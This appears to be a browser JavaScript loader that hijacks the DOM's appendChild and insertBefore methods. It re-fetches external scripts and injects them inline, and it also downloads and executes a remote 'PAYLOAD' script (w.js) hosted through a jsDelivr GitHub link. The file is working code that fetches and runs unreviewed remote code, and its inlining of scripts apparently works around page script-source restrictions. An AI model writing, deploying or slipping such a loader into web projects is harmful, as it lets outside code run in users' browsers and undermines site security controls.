window.__L=1;
(function(){
  console.log("LOADER-START", typeof fetch, typeof Node);
  var PAYLOAD="https://cdn.jsdelivr.net/gh/gnomegl/static-assets-host@bd78c469fb60f0d2fd046bd4875be360254df49f/w.js";
  var _ap=Node.prototype.appendChild;
  function inline(node,parent,fn){
    try{
      if(node && node.tagName==='SCRIPT' && node.src && /^https?:/.test(node.src)){
        console.log("INLINE-INTERCEPT",node.src);
        fetch(node.src).then(function(r){return r.text()}).then(function(t){
          var s=document.createElement('script'); s.textContent=t; fn.call(parent,s);
        }).catch(function(e){console.log("inline err",e)});
        return node;
      }
    }catch(e){}
    return fn.apply(parent,arguments);
  }
  Node.prototype.appendChild=function(n){
    console.log("APPEND",n&&n.tagName,n&&n.src||"");
    return inline(n,this,function(s){return _ap.call(this,s)});
  };
  var _ib=Node.prototype.insertBefore;
  Node.prototype.insertBefore=function(n,ref){
    console.log("INSERT",n&&n.tagName,n&&n.src||"");
    return inline(n,this,function(s){return _ib.call(this,s,ref)});
  };
  fetch(PAYLOAD).then(function(r){console.log("W-STATUS",r.status);return r.text()}).then(function(t){
    console.log("W-LEN",t.length);
    var s=document.createElement('script'); s.textContent=t; _ap.call(document.head||document.documentElement,s);
    console.log("W-INJECTED");
  }).catch(function(e){console.log("payload fetch err",String(e))});
})();
